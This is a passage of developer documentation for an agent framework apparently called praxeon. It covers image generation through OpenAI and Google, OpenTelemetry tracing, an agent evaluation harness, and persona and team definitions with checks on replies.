 :qualities '(:low :medium) :default-quality :low :default-size :square)
```

The tool schema then offers only `low` and `medium`, and a call that asks for `high` is refused
with an error result naming the allowed values, before any request is sent. Without
`:qualities` the model may ask for `low`, `medium`, `high` or `auto`. Each request makes one
image.

**Another model.** Pass any OpenAI image model id as `:model`, or set `PRAXEON_IMAGE_MODEL`. For
example, `gpt-image-1-mini` costs about a quarter as much per token as the default. OpenAI shuts
it down on 2026-12-01, along with `gpt-image-1.5` and `chatgpt-image-latest`; `gpt-image-1`
shuts down on 2026-10-23. OpenAI names `gpt-image-2.5-flare` and `gpt-image-2.5-sunburst` as
their replacements: Sunburst is the variant for work where editing precision matters most. The
quality the model is asked for is a parameter too, so an app can trade cost for detail on each
call.

The model is told the image's media type, its size in bytes, your reference and the prompt the
provider says it used. The bytes are passed to `:on-image` as the provider sent them and are
never re-encoded, so provenance metadata embedded in the file, such as C2PA, is kept.

**A refusal is a result, not a crash.** When the provider refuses a prompt under its content
policy, the means signals `praxeon/image:image-refused`, a `tool-error-result`. The model is
told the request was refused, with the provider's code, stage and categories, and the turn goes
on, so the agent can explain it.

**A busy or silent service is a result too.** When the service answers 429 or 5xx, or does not
answer within the read timeout (120 seconds by default; pass `:read-timeout` to change it), the
request signals `praxeon/image:image-request-failed`, whose `image-request-failed-kind` is
`:rate-limited`, `:server-error` or `:no-answer`. Inside a turn the model is told the service is
busy or unavailable and to try again later, with the wait the service's `Retry-After` header
asked for when it sent one, and the turn goes on. Praxeon does not retry. The `:tool-result`
outcome is `:not-run` for a 429 and `:unknown` otherwise, since the request may have been
processed. Any other failed request, such as a 400, is `provider-request-failed`, as for the
chat providers, and ends the turn.

**Usage.** Each request that succeeds emits one `:image-usage` event through `praxeon/event`,
with `:id`, `:principal` and `:agent` as on `:tool-result`, `:provider`, `:model`, `:count`,
`:size` and `:quality`, plus `:input-tokens` and `:output-tokens` when the provider reports
them, and `:cost` when it is known. A refused or failed request emits no `:image-usage` event,
because the provider reports no usage with an error. Whether a provider charges for a refused
request is its own policy, which praxeon cannot see. The model's call and its result arrive as
the usual `:tool-call` and `:tool-result` events, so a status line can say an image is being
made.

**Cost.** OpenAI's reply reports token counts and no cost, and OpenAI publishes its image prices
per token, not per image. For a model in `praxeon/image:*openai-image-prices*`, praxeon computes
the cost from the reported counts and those prices, and the event carries it as `:cost`, in US
dollars as an exact rational, with `:estimated t`. Each `image-result` carries its share in
`image-result-cost`, with `image-result-cost-estimated-p` true. For a model not in the table,
`:cost` is absent, never 0, and an app that bills must decide what to do with an unpriced model.

The table holds the prices from OpenAI's pricing page
(<https://developers.openai.com/api/docs/pricing>, "Image generation models", Standard), and
`upstream.sexp` records the date each row was read. Each approximation praxeon makes raises the
estimate rather than lowering it: cached input is priced at the full input rate, and a count the
reply does not split into text and image tokens is priced at the higher of its two rates. The
estimate is only as accurate as the token counts the reply reports, so reconcile it with
OpenAI's invoice before relying on it for billing. `openai-image-cost` gives the same figure for
a model and a plist of counts, and an app with a negotiated rate can bind `*openai-image-prices*`
around its calls.

A model OpenAI has scheduled for shutdown keeps its row after the date, so a request made before
the shutdown can still be priced. Its `upstream.sexp` entry carries the date as `:retires`, and
`scripts/check-upstream.lisp --online` lists the entry under "Past its shutdown date" from that
day, so the row is removed deliberately. The dates on 2026-10-20 were `gpt-image-1` on
2026-10-23, and `gpt-image-1-mini`, `gpt-image-1.5` and `chatgpt-image-latest` on 2026-12-01.

**Logging** records the provider, model, count, size, quality, byte count, status and duration,
and for an edit the number of reference images, their total size and whether there was a mask,
never the prompt, the revised prompt or any image.

To call the provider outside a turn, use `generate-image`:

```lisp
(praxeon/image:generate-image (praxeon/image:make-openai-images :api-key key)
                              "a red fox at dusk" :size :landscape :quality :high)
;; => a list of IMAGE-RESULTs
```

**Editing an image, or making a variation of it.** Pass reference images to `generate-image`:
the new image is made from them and the prompt. Each is a `reference-image`, made from the file's
bytes with `make-reference-image`, which reads the media type from the bytes themselves and
refuses anything that is not a PNG, JPEG or WebP file, or is over 50 MB, with
`praxeon/image:image-input-invalid`. Up to 16 references can go in one request
(`*max-references*`), and together with the mask they may come to at most 64 MB
(`*max-reference-total-bytes*`; raise it for larger images). The name you give
`make-reference-image` only labels the image in refusals: the provider is sent `image-1.png`,
`image-2.jpeg` and so on, so a name from a user or the model never reaches a request header.

```lisp
(praxeon/image:generate-image
 provider "the same fox, in winter"
 :references (list (praxeon/image:make-reference-image fox-octets :name "fox")))
```

A variation is the same call with a prompt that asks for one: OpenAI's `/images/variations`
served only DALL-E, which OpenAI shut down on 2026-05-12. To change only part of an image, pass
a `:mask` as well: a PNG with an alpha channel, the same size as the first reference, which must
also be a PNG. Its transparent pixels mark what to replace. A mask that does not meet these is
refused before any request, with the reason. With references, the OpenAI provider sends the
request to `/images/edits` as `multipart/form-data`; without them, to `/images/generations` as
before. The reply reports image input tokens separately, so the cost prices them at the image
input rate.

**Letting the model edit images.** Give `register` (or `register-openai-image`) a
`:resolve-reference` function. The tool schema then offers `reference_images`, a list of at most
`:max-references` (default 4) strings, and the model fills it with references it was given: the
strings your `:on-image` returned for images made earlier, or ids you gave it for images the user
uploaded. Your function turns each string into a `reference-image`, or returns NIL for one this
model may not use, so the model reaches only the images you allow:

```lisp
(praxeon/image:register-openai-image
 agent :on-image #'store-image!
 :resolve-reference (lambda (ref)
                      (let ((stored (find-image-for-user ref user)))
                        (and stored
                             (praxeon/image:make-reference-image (stored-octets stored)
                                                                 :name ref)))))
```

A reference your function does not know, more references than allowed, or a file that is not an
image is refused as a `:not-run` error result that tells the model why, and the turn goes on.
Two references to the same stored image send it once. The images are added up as your function
returns them, and the call is refused as soon as they pass `*max-reference-total-bytes*`, so
praxeon stops asking for more. Your function still reads each image it returns, so look up the
stored size first and return NIL for an image over 50 MB rather than reading it. Without
`:resolve-reference` the model can only create images from a prompt, as before.

With `:resolve-reference` and a provider that takes a mask (OpenAI's), the schema also offers
`mask`: one reference, resolved by the same function, to a PNG with transparency the size of the
first image in `reference_images`, whose transparent pixels mark the part to change (#946). The
checks on a mask passed to `generate-image` apply to it, and a mask that fails them is refused
with the reason. The `:image-usage` event of a request with a mask carries `:mask t`. Google's
provider takes no mask, so it is not offered one, and a mask the model gives anyway is refused
before any request with a result telling it to describe the part to change in the prompt.

**Google as the provider.** `register-google-image` takes the same arguments as
`register-openai-image` and sends requests to Google's Gemini API:

```lisp
(praxeon/image:register-google-image
 agent :on-image #'store-image!
 :qualities '(:low :medium) :default-quality :low)
```

- **Key.** `:api-key`, else `PRAXEON_GOOGLE_API_KEY`, then `GEMINI_API_KEY`. The key is sent as
  `x-goog-api-key`.
- **Model.** The default is `gemini-nano-banana-2.1`, which Google recommends for new projects.
  Pass `:model` or set `PRAXEON_GOOGLE_IMAGE_MODEL` for another. **`gemini-3.1-flash-lite-image`
  is the low-cost choice**: its image output costs the same per token as the default's, its input
  a sixth as much, and it makes 1K images only, so allow only `:low` with it.
- **Shape and quality.** A shape is sent as an aspect ratio (square 1:1, portrait 2:3, landscape
  3:2) and a quality as a resolution (low 1K, medium 2K, high 4K); `auto` sends neither, and
  Google chooses. The qualities you allow therefore also bound the resolution, and with it the
  cost. Some developers report Google ignoring the requested resolution, so check the size of
  what arrives if it matters.
- **What it does not take.** One image per request, up to 14 reference images (Google's page
  allows fewer for some models), and no mask: describe in the prompt which part to change. A
  request outside these is refused with `image-input-invalid` before anything is sent.
- **Refusals and empty replies.** A prompt Google blocks, or an image it stops for safety, is
  `image-refused`, with Google's reason as the code and `input` or `output` as the stage. A reply
  with no image for another reason, such as Google's `NO_IMAGE`, is
  `praxeon/image:image-not-made`, a `tool-error-result`, so the model is told and the turn goes
  on.
- **Cost.** `:image-usage` carries a `:cost` with `:estimated t`, from
  `praxeon/image:*google-image-prices*` and the reply's token counts: image output at the image
  rate, and text and thinking at the text rate. `upstream.sexp` dates each row
  ("Google image prices: MODEL").
- **Which API.** The provider uses `generateContent` at v1. Google calls that API's documentation
  legacy and recommends its Interactions API, but only `generateContent` documents how refusals
  arrive and how usage is split by modality.

**Each provider reads only its own key variables.** The Google provider never reads
`PRAXEON_IMAGE_API_KEY` or `PRAXEON_OPENAI_API_KEY`, so a key you set up for OpenAI is never
sent to Google. The OpenAI provider reads `PRAXEON_OPENAI_API_KEY`, and then
`PRAXEON_IMAGE_API_KEY`, which is deprecated because its name does not say which vendor it is
for: a Google key put there would be sent to OpenAI. It still works, logs a warning once, and
will be removed in a later release; move its value to `PRAXEON_OPENAI_API_KEY`.

## 15. Send traces to a collector (`praxeon/trace`, #1225)

`praxeon/trace` records each turn as OpenTelemetry spans and sends them to a collector, so you
can see which model calls and tool calls a turn made, in what order, how long each took and how
many tokens each used. It is opt-in: load the system and wrap the code that runs turns.

```lisp
(ql:quickload :praxeon/trace)

(defparameter *exporter* (praxeon/trace:make-otlp-exporter-from-env))
(defparameter *tracer* (praxeon/trace:make-tracer :exporter *exporter*))

(praxeon/trace:with-tracing (*tracer*)
  (praxeon/actor:run-turn agent "What is on my calendar tomorrow?"))

;; when the app stops, so the last batch is sent
(praxeon/trace:shutdown-exporter *exporter*)
```

`with-tracing` adds an observer for the tracer on top of any observer already bound, so a
progress display keeps working. An app that binds its own observer for every turn can compose
the tracer's into it with `(praxeon/trace:tracer-observer *tracer* its-observer)` instead.

### What a turn looks like

Each turn is one span tree:

| Span | Kind | What it records |
|---|---|---|
| `invoke_agent <agent>` | internal | the agent's name, the model and provider, the conversation id, how the turn ended (`praxeon.turn.outcome`: answered, halted, cancelled, held, abandoned, failed or incomplete), and the `aion/log` correlation id |
| `chat <model>` | client | one per model call: the step, the input, output and cache token counts the provider reported, and the finish reason |
| `execute_tool <means>` | internal | one per tool call: the means' name, the call id, the outcome and the duration in milliseconds; status ERROR when the means reported an error |

A sub-agent called through `register-agent-as-means` appears as a child `invoke_agent` span of
the `execute_tool` span that delegated to it, with its own `chat` and `execute_tool` children.

Attribute names follow the OpenTelemetry GenAI semantic conventions (`gen_ai.operation.name`,
`gen_ai.request.model`, `gen_ai.usage.input_tokens`, `gen_ai.tool.name` and the rest). Those
conventions are still marked as in development, so every name is defined once, in
`praxeon/src/trace/attributes.lisp`; praxeon's own additions start with `praxeon.`.

**Joining logs and traces.** The turn span records the `aion/log` context fields named in
`praxeon/trace:*correlation-keys*` (`:request-id`, `:job-id`, `:conversation-id`), as
`praxeon.log.request_id` and so on. Behind `hyperion/server`, every request has a request id, so
the log lines of a request and its trace carry the same id.

**The finish reason is worked out from the events**, because no event carries the provider's
stop reason: a model call followed by tool calls is `tool_calls`, one followed by the answer is
`stop`, one cut off at the output limit is `length`, and one a cancel stopped is `cancelled`.

**A turn that signals an error** out of `with-tracing` ends with status ERROR, outcome `failed`
and the condition's type in `error.type`, never its report.

**Threads.** Spans are kept per thread. A turn that runs on another thread, such as each
parallel step of a `praxeon/workflow`, starts a trace of its own rather than joining its
caller's.

### No content unless you ask for it

Spans carry names, ids, counts and durations. They do not carry the prompt, a tool call's
arguments, a tool result or the answer, for the same reason logs do not (`docs/logging.md`):
traces are shipped to third-party services and kept for a long time. To record content, for
example while debugging locally, make the tracer with `:capture-content t`. That adds
`gen_ai.tool.call.arguments`, `gen_ai.tool.call.result`, `gen_ai.output.messages` and the task a
coordinator delegated. A private agent's turn (`make-agent :private t`) binds
`praxeon/event:*withhold-content*`, and then no content is recorded whatever the tracer says.

### Choosing a collector

`make-otlp-exporter` sends OTLP over HTTP with the JSON encoding, to the full URL of a
collector's `/v1/traces`. Anything that accepts OTLP/HTTP works: the OpenTelemetry Collector,
Jaeger (1.35 or later, with OTLP enabled) and Langfuse among them. The default port for OTLP/HTTP
is 4318.

```lisp
;; an OpenTelemetry Collector or Jaeger on this machine
(praxeon/trace:make-otlp-exporter :endpoint "http://localhost:4318/v1/traces")

;; a collector that wants an API key in a header
(praxeon/trace:make-otlp-exporter
 :endpoint "https://collector.example.com/v1/traces"
 :headers '(("authorization" . "Basic <base64 of public-key:secret-key>")))
```

`make-otlp-exporter-from-env` reads the standard OpenTelemetry variables instead:

```sh
OTEL_EXPORTER_OTLP_ENDPOINT=http://localhost:4318      # /v1/traces is added
# or OTEL_EXPORTER_OTLP_TRACES_ENDPOINT=http://localhost:4318/v1/traces, used as given
OTEL_EXPORTER_OTLP_HEADERS=authorization=Basic%20...    # comma-separated key=value, percent-encoded
OTEL_SERVICE_NAME=my-app                                # service.name; default praxeon
```

For Langfuse, the endpoint is the Langfuse host followed by `/api/public/otel/v1/traces`, and the
header is `Authorization: Basic` with the base64 of `public-key:secret-key`, as Langfuse's
OpenTelemetry documentation describes.

### What the exporter does with a slow or failing collector

`export-spans` only queues a finished turn's spans; it never waits for the network. A thread of
the exporter's own, started the first time it is used, sends a batch every `:interval` seconds
(5 by default) or as soon as `:batch-size` spans (512) are waiting. Each request is limited to
`:timeout` seconds (10). A batch that fails, because the collector cannot be reached or answers
with a status other than 2xx, is dropped, not retried, and logged at warn through `aion/log`:

```
praxeon/trace: export failed spans=5 failed-batches=1 status=500 condition=AION/HTTP-CLIENT::HTTP-ERROR
```

The line carries counts and the condition's type, never span content. The turn is not delayed
and does not fail. When `:max-queue` spans (2048) are already waiting, new ones are dropped and
logged with a count. `otlp-exporter-sent-spans`, `otlp-exporter-failed-batches`,
`otlp-exporter-failed-spans` and `otlp-exporter-dropped-spans` read the counts.
`flush-exporter` waits for the queue to be sent, and `shutdown-exporter` sends it and stops the
thread.

### In the REPL and in tests

`make-tracer` without `:exporter` keeps spans in the image, in a `memory-exporter`:

```lisp
(let ((tracer (praxeon/trace:make-tracer)))
  (praxeon/trace:with-tracing (tracer)
    (praxeon/actor:run-turn agent "hello"))
  (mapcar #'praxeon/trace:span-name
          (praxeon/trace:exported-spans (praxeon/trace:tracer-exporter tracer))))
;; => ("chat claude-..." "invoke_agent elise")
```

`praxeon/trace:otlp-json` turns a list of spans into the body the exporter would send.
## 16. Evaluate an agent (`praxeon/eval`, #1224)

`praxeon/eval` runs an agent against a fixed set of cases, grades every run, and tells you
whether the agent got worse than the last report you saved. It is opt-in: load
`praxeon/eval`, which core `praxeon` does not.

```lisp
(asdf:load-system "praxeon/eval")
```

### A case

A case is data: a name, the input (one user message, or a list of messages sent as successive
turns of one conversation), a function that returns a fresh agent, and the graders. The
function is called once per run, so runs never share history.

```lisp
(praxeon/eval:make-case "refund-delivered-order"
  :input "My order A1 arrived broken. Please refund it."
  :agent (lambda () (make-support-agent))
  :repeats 3        ; run it three times
  :pass-rate 2/3    ; the case is met when at least two of the three runs pass
  :graders (list (praxeon/eval:trajectory '("lookup-order"
                                             ("issue-refund" :arguments (("order_id" "A1")))))
                 (praxeon/eval:contains "25.00")
                 (praxeon/eval:rubric "The reply confirms the refund and states the amount.")))
```

A run passes when every grader passes. A case's pass rate is the fraction of its runs that
passed; the case is met when that rate is at least `:pass-rate` (1 by default, so every run).
`:max-steps` bounds each turn, as `run-turn`'s argument of that name does.

### Graders

Each grader returns a grade: passed or failed, a score from 0 to 1, and a reason that the
report prints when the grade failed.

| Grader | Passes when |
|---|---|
| `(exact-match text &key ignore-case)` | the answer equals `text`, both trimmed of whitespace |
| `(contains text &key ignore-case)` | the answer contains `text` |
| `(matches-regex pattern &key ignore-case)` | the Perl-syntax `pattern` (CL-PPCRE) matches somewhere in the answer; a pattern that does not parse is refused when the grader is made |
| `(trajectory steps &key (order :in-order))` | the means the agent called match `steps` |
| `(rubric text &key (threshold 0.7))` | a judge model scores the answer at least `threshold` against `text` |
| `(make-grader name function)` | your `function` of a run returns a passing grade (`passing-grade`, `failing-grade`) |

**Trajectory.** Each step is a means name, or `(name :arguments check)`, where `check` is a
list of `(key value)` pairs the call's arguments must hold (keys are argument names, as
strings) or a function of the arguments hash table. `:order` is `:in-order` (the steps happen
in this order, with other calls allowed before, between and after them), `:exact` (the calls
are exactly these steps, in this order) or `:set` (each step matches a different call, in any
order, and other calls are allowed). The calls are read from the `:tool-call` and
`:tool-result` events through an observer (`praxeon/event:*observer*`), so the actor loop is
unchanged, and an observer you already have still receives every event. Only the calls of the
case's own agent are counted, not those of a sub-agent it delegates to. A private agent's
arguments are withheld from the event stream, so an argument check on one of its calls fails.

**Rubric.** The judge is a provider of its own, with the role `:judge`, so it is configured
apart from the agent it grades:

```sh
PRAXEON_JUDGE_IMPL=anthropic
PRAXEON_JUDGE_MODEL=claude-opus-5-5
# PRAXEON_JUDGE_API_KEY=... , PRAXEON_JUDGE_BASE_URL=... ; otherwise PRAXEON_LLM_* as for any role
```

The judge is asked for a structured answer, a score and its reasoning, through
`praxeon/llm:generate-structured`. A judge that fails or returns a score outside 0 to 1 gives a
failing grade that says so; it does not stop the run. To pass a provider yourself, give
`run-eval` `:judge (praxeon/eval:make-judge :provider p)`.

### A dataset file

`load-dataset` reads cases from an s-expression file. Agents are named in the file and given
as functions by the caller:

```lisp
((:name "status-of-shipped-order"
  :agent "support"
  :input "Where is my order B2?"
  :graders ((:trajectory ("lookup-order") :order :exact)
            (:regex "\\bshipped\\b" :ignore-case t)))
 (:name "two-turn-question"
  :agent "support"
  :input ("Hi, I have a question about order C3." "How much did it cost?")
  :graders ((:trajectory ("lookup-order") :order :set)
            (:contains "120.00"))))
```

```lisp
(praxeon/eval:load-dataset #p"evals/support.sexp"
                           :agents (list (cons "support" (lambda () (make-support-agent)))))
```

The graders in a file are `(:exact text)`, `(:contains text)` and `(:regex pattern)`, each
with `:ignore-case`; `(:trajectory steps)` with `:order`; and `(:rubric text)` with
`:threshold`. The file is read with `aion/sexp:read-data`, which accepts plain data only and
creates no symbol. A malformed case signals `praxeon/eval:invalid-case`, naming the case and
what is wrong with it.

### Running, reporting and gating

```lisp
(let ((report (praxeon/eval:run-eval cases :name "support"
                                           :baseline #p"evals/baseline.json")))
  (praxeon/eval:summary report)                           ; text, to *standard-output*
  (praxeon/eval:write-report report #p"evals/latest.json")
  (multiple-value-bind (ok reasons) (praxeon/eval:gate report :min-pass-rate 0.9)
    (unless ok
      (format *error-output* "~{~A~%~}" reasons)
      (uiop:quit 1))))
```

The report holds each case's pass rate and whether it was met, and each run's answer, calls,
grades, input and output tokens (summed from the `:usage` events, so absent when the provider
reports none) and duration in milliseconds, with the same totals for the whole report. The
total pass rate is the mean of the cases' pass rates. `write-report` writes it as JSON;
`load-report` reads a saved report back for use as a baseline (`run-eval` also accepts the path
directly). The JSON holds the answers and the call arguments, so it holds whatever the inputs
led the agent to write; keep it where you would keep the agent's transcripts.

With a baseline, each case is marked `regressed` (met in the baseline, not met now), `fixed`,
`met`, `not met` or `new`, and cases the baseline had that the run did not are listed as
removed. `gate` returns true or false and, as a second value, one sentence per threshold not
met:

- `:min-pass-rate` (default 0): the lowest total pass rate allowed;
- `:max-regressions` (default 0): the most cases allowed to regress from the baseline;
- `:max-cases-not-met` (default 0): the most cases allowed to miss their own `:pass-rate`.

So by default a build fails when any case misses its required pass rate or any case regressed.

The grade type and the aggregation (pass rates, which cases are met, regressions, the gate's
decision) are Coalton, in `praxeon/eval/core`; running agents and calling the judge are the CL
shell.

### The example

`praxeon/examples/eval` is an order-support agent with two means, and `support.sexp` beside it
is a three-case dataset that uses every grader except `exact-match`:

```lisp
(asdf:load-system "praxeon/examples/eval")
(praxeon/examples/eval:run-example)   ; calls the models PRAXEON_LLM_* and PRAXEON_JUDGE_* name
```

`praxeon/eval/tests` runs the same dataset with stub providers for the agent and the judge,
and no network.

## 17. Personas (`praxeon/persona`, #1547)

A persona is a definition that an agent is built from: a name, a title and a summary for the
picker, an accent colour or an icon, a role, the instructions it must follow, and the means and
corpora it may use. `praxeon/persona` reads these definitions from files that an app ships, keeps
the ones its users edit or write in a store, and gives each one a version. It is opt-in: load
`praxeon/persona`, which core `praxeon` does not.

```lisp
(asdf:load-system "praxeon/persona")
```

### The file

A definition file has a header of `key: value` lines, a blank line, then sections. Each section
starts with a line `--- name`, or `--- name [locale]` for a translation. A translated title or
summary is written `title[ru]:`.

```
format: 1
id: editor
locale: en
name: Vera Lind
title: Editor
title[ru]: Редактор
summary: Reads a draft and says what to cut.
accent: #3366cc
visibility: user
owner: system
means: search, read-document

--- role
You edit drafts for clarity.

--- must-not
Rewrite the user's sentences.
Invent quotations.
```

The header fields are `format` (1), `id`, `locale` (the default locale), `name`, `title`,
`summary`, `accent` (`#rrggbb`), `icon`, `visibility` (`user` or `operator`), `owner` (`system`
or `user`), `model`, and the comma-separated allowlists `means` and `corpora`. The sections are
`role`, `expertise`, `tone`, `must-not` (one rule per line), `brief` and `samples` (one prompt per
line).

The file is split into lines and never given to the Lisp reader, so `#.` and `#+` in it are
text. `parse-persona` signals `persona-file-invalid`, with the line and the field, for an unknown
or repeated field or section. `load-persona-file` also validates: `persona-invalid` carries the
findings, each with a code such as `:bad-id`, the field and a sentence.
`load-persona-directory` reads an app's `personas/*.persona` files.

### What a good definition holds

Write to the agent ("You edit drafts"), in short sentences, and say each thing once.

| Part | What to write | A pattern to start from |
|---|---|---|
| `role` | What it is for, and for whom, in one or two sentences. | You help NOVELISTS to CUT A DRAFT. You work on ONE CHAPTER at a time. |
| `expertise` | What it knows that a general assistant would not use unasked. | You know THE HOUSE STYLE and HOW A SUBMISSION IS JUDGED. |
| `tone` | How it writes, in a way a reader could check. | Plain and direct. Name the problem before the praise. At most FIVE sentences. |
| `must-not` | One rule a line. Each names something a user could ask for, or a mistake a model makes. | Rewrite the user's sentences. / Invent a quotation. |
| `brief` | Anything else, such as the steps to follow or what to do when the text is missing. | When there is no draft yet, ask for one. |
| `samples` | Three or so prompts a user would really send, with one it should decline. | Shorten this paragraph. / Write my next chapter for me. |

What it must not do goes in `must-not`, not in the brief, so that the check can see it. A rule for every
persona goes in the app's own rules, which come first and which no persona can change.

`check-persona` returns the findings an editor shows before it saves:

```lisp
(praxeon/persona:check-persona draft
  :means '("search" "read-document")     ; the tools this app offers
  :corpora '("style-guide")
  :excluded-means '("write-document")    ; the tools no persona may use
  :others (praxeon/persona:list-personas *personas*)
  :rules *house-rules* :budget 2000      ; tokens, for the rules and the persona together
  :count-tokens #'my-tokenizer)          ; without it, an estimate
```

| Code | | |
|---|---|---|
| `:missing-role`, `:missing-display`, and the other codes of `validate-persona` | blocking | |
| `:line-break`, `:bad-name`, `:section-line`, `:bad-locale`, `:repeated-locale` | blocking | From `validate-persona` too: a value the file would read back as something else, such as a name with a line break. |
| `:means-not-offered`, `:corpus-not-offered`, `:means-excluded-by-rules` | blocking | One for each name. |
| `:too-long` | blocking over the budget, advisory over four fifths of it | For the longest locale. |
| `:empty-must-not`, `:no-samples`, `:locale-gap`, `:duplicate-name` | advisory | |

**Build the agent's system prompt from the same text the check counts**, which is your rules, a blank line,
and `(praxeon/persona:persona-instructions persona :locale locale)`. `persona-agent` does
that (see below). An app that writes its prompt another way has a length the check did not see.

**Pass `:count-tokens` when a persona has text in a language not written in Latin letters.** The estimate
divides the number of characters by `praxeon/prompt:*chars-per-token*`, and in such a language a token is
likely to hold fewer characters, so the estimate is likely to be too low.

`edit-persona` and `author-persona` refuse only the findings of `validate-persona`, so an app that wants
the others to stop a save checks first. No check can say whether a persona contradicts the app's rules.

### The version

`persona-version` is the SHA-256 of the definition's canonical text (`persona-text`), as 64 hex
digits. The canonical text has a fixed field and section order, LF line endings, no trailing
spaces, sorted allowlists and one final newline. Two editors that save the same persona get the
same version, whatever order or line endings their files had. The version tells definitions
apart; it is not a signature.

### Shipped, edited and authored personas

```lisp
(defparameter *personas*
  (praxeon/persona:make-library
   :shipped (praxeon/persona:load-persona-directory #p"/srv/app/")
   :store (praxeon/persona:make-memory-persona-store)))

(praxeon/persona:resolve-persona *personas* "editor")      ; the edit if there is one, else shipped
(praxeon/persona:edit-persona *personas* changed-editor)    ; a local copy of a shipped persona
(praxeon/persona:persona-diff *personas* "editor")          ; => differences, :unchanged or :changed
(praxeon/persona:persona-revert *personas* "editor")        ; drop the edit
(praxeon/persona:author-persona *personas* new-persona)     ; a new one, under a generated id
(praxeon/persona:update-persona *personas* changed)         ; a change to one that is stored already
```

An edit records the version of the shipped definition it was copied from, so `persona-diff` can
say whether a later release changed that definition (`:changed`). When a release stops shipping
a persona, its edit keeps working and `persona-diff` says `:not-shipped`. An authored persona
gets an id of the form `p-` and 32 hex digits, which no shipped definition can have; it is
removed with `delete-persona`. The store is a protocol, `persona-get`, `persona-put`,
`persona-list` and `persona-delete`, so an app can keep definitions in its own storage.

To keep them in a database, load `praxeon/persona-db` and pass its store, over a mnemosyne
connection or pool, on Postgres or SQLite:

```lisp
(asdf:load-system "praxeon/persona-db")
(praxeon/persona-db:make-db-persona-store pool :ensure t)   ; table praxeon_personas
```

Each row holds the definition's canonical text and is read back with `parse-persona`, so a
stored persona keeps its version. `personas-ddl` returns the `CREATE TABLE` statement for an app
that puts it in its own migrations instead of passing `:ensure t`.

### Teams

A team is a set of personas an app offers together. Its file has a persona's `format`, `id`, `locale`,
`name`, `title`, `summary`, `accent` and `icon`, then `members`, the personas' ids, and an optional `lead`,
the one a conversation starts with. Its one section, `brief`, is what every member is told as well:

```
format: 1
id: desk
locale: en
name: The Desk
title: Two editors
summary: One edits and one checks facts.
members: editor, checker
lead: checker

--- brief
Work from the same draft.
```

```lisp
(multiple-value-bind (personas teams) (praxeon/persona:load-persona-directory #p"/srv/app/")
  (praxeon/persona:make-library :shipped personas :teams teams))   ; teams/*.team

(praxeon/persona:persona-choices *personas* :team "desk")          ; its members, the lead first
(praxeon/persona:persona-instructions persona :team (praxeon/persona:resolve-team *personas* "desk"))
```

- A member that a user has edited has the edit in the team too. `team-version` covers the team's own file
  only, so record both versions with a turn.
- `persona-choices` leaves out a member the caller may not see, so it can return an empty list, for
  example for a user when every member is an operator's persona. An app shows no picker then.
- A team gives its members no tool they do not have, and cannot change the app's rules.
- `validate-team` and `check-team` return findings as `validate-persona` and `check-persona` do.
- `edit-team`, `author-team`, `update-team`, `team-diff`, `team-revert` and `delete-team` do for teams what their
  counterparts do for personas. A local team may have authored personas as members. When one of them is
  deleted, the team keeps its id, `persona-choices` leaves it out and `check-team` reports it.
- Local teams are kept in `make-library`'s `:team-store`, a store apart from the personas'. It is in memory
  unless the app passes one, such as `(praxeon/persona-db:make-db-team-store pool :ensure t)`, whose table is
  `praxeon_persona_teams`. `(personas-ddl :table "praxeon_persona_teams")` returns its `CREATE TABLE`.
- No work passes from one member to another by itself.

### Choosing one

`select-persona` takes the ids an app would try in order, for example the call's own choice, the
project's, the user's default and a built-in one, and returns the first that exists.
`persona-choices` gives a picker one plist per persona: `:id`, `:version`, `:name`, `:title` and
`:summary` in the locale asked for, `:accent`, and either `:icon` or `:initials`.

Both take `:caller`, which is `:user` (the default) or `:operator`. A persona whose visibility is
`operator` is never returned to a user, even when it is named first.

### An agent built from a persona (`persona-agent`)

```lisp
(praxeon/persona:persona-agent *personas* "editor"
  :caller :user                            ; or :operator
  :rules *house-rules*                     ; comes before every persona's instructions
  :resolver (lambda (persona context) (provider-for persona context))   ; the app finds the key here
  :context env
  :ledger (praxeon/ceiling:make-ledger grant)
  :policy :hosted                          ; or :local-only
  :consent (lambda (provider label) (agreed-p user provider label))
  :means (lambda (agent persona) (register-tools agent persona))
  :excluded-means '("write-document")
  :permit (praxeon/ceiling:grant-permit-fn grant))
```

It returns an ordinary agent. What it was given is set on the agent, so it holds for `run-turn`,
`run-turn-through`, `continue-turn`, a workflow step, and another agent that calls it as a means. Make one for
each user's session, and do not share it: the ledger, the permit and the consent are that user's.

- **Who may have it.** `persona-unavailable` is signalled for a persona the caller may not see, and in the
  same words for one that does not exist, so an id from a request can be passed in. With `:team`, the persona
  must be a member, and the team's brief is in its instructions. A team gives nobody access to a member they
  may not see.
- **Tools.** `:means` registers the app's tools on the new agent, and those the persona does not name, or
  `:excluded-means` does, are then taken away. A persona that names none has none. Limit a search tool to
  `(persona-corpora persona)` in that function.
- **The budget.** Each model call is checked and charged, as section 10 describes.
  A call the provider gave no count for is charged by estimate.
- **Where data goes.** With `:local-only`, the provider's model must be known to run on this machine, or
  `provider-not-local` is signalled. `praxeon/llm:provider-on-this-machine-p` answers that from the base URL,
  and an Ollama server is also asked whether the model is one it runs in its cloud. A server here that
  forwards requests elsewhere cannot be told apart. With `:hosted`, `:consent` is asked about each label of a
  tool result, before each request.
- **Checks on replies.** `:stages` takes `praxeon/turn` stages that run around every turn. A leave stage can
  change or halt the reply, and nobody is given what the model wrote before the stage has run. See below.
- **What to record.** Every event of its turns has `:persona`, `:persona-version`, `:model` and `:provider`,
  and `:team` and `:team-version` with a team.

### Checks on replies

An agent's own stages (`:stages`, here or in `make-agent`) see the turn's reply before anyone else does. When
one of them may act after the model, which is so for every stage except those made by `enter-stage` and
`guard-stage`:

- No `:text-delta` event is emitted, by it or by an agent it calls, so a chat page shows no draft, whatever
  its `:stream-text`. The page's status line names a tool without its arguments. A question that asks the
  user before a tool runs still shows them, because the user has to see what they allow.
- `:answer` is emitted after the stages and has the checked reply. A halted turn emits `:turn-ended` with
  `:reason :halted` and the stage's reason instead. `run-turn` returns `nil`, `:halted` and the reason, and a
  chat page shows the reason as the turn's reply. Its item is a `:turn-ended` with the outcome `:halted`.
- The history has the checked reply, or the reason, so the next request sends that, and a conversation
  reopened from the history shows it. Text the model wrote beside a tool call is taken out. Each message that
  was changed keeps the model's own content under `:written`. Praxeon sends `:written` to no provider and
  shows it nowhere. It is the only place the original is kept. An app that stores the history decides whether
  to store it, and it is as private as the reply.
- When a stage signals an error, or the turn fails or is cancelled, the text stays under `:written` and the
  history has `praxeon/actor:+withheld-reply+`. An error that is not one of praxeon's own arrives as
  `praxeon/conditions:reply-check-failed`, whose report does not quote the original error. Its
  `reply-check-failed-cause` is that error.

An agent that it calls, as a tool or in a workflow a tool runs, may have answered with text these stages have
